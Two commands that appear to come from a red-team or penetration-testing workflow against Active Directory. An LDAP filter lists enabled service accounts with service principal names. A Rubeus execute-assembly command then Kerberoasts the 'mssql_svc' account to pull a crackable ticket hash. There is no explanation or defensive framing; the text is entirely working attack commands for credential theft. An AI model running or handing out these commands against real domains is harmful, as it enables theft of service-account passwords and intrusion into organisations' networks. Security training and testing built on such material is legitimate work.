ldapsearch (&(samAccountType=805306368)(servicePrincipalName=*)(!samAccountName=krbtgt)(!(UserAccountControl:1.2.840.113556.1.4.803:=2))) --attributes name,samAccountName,servicePrincipalName

execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /user:mssql_svc /nowrap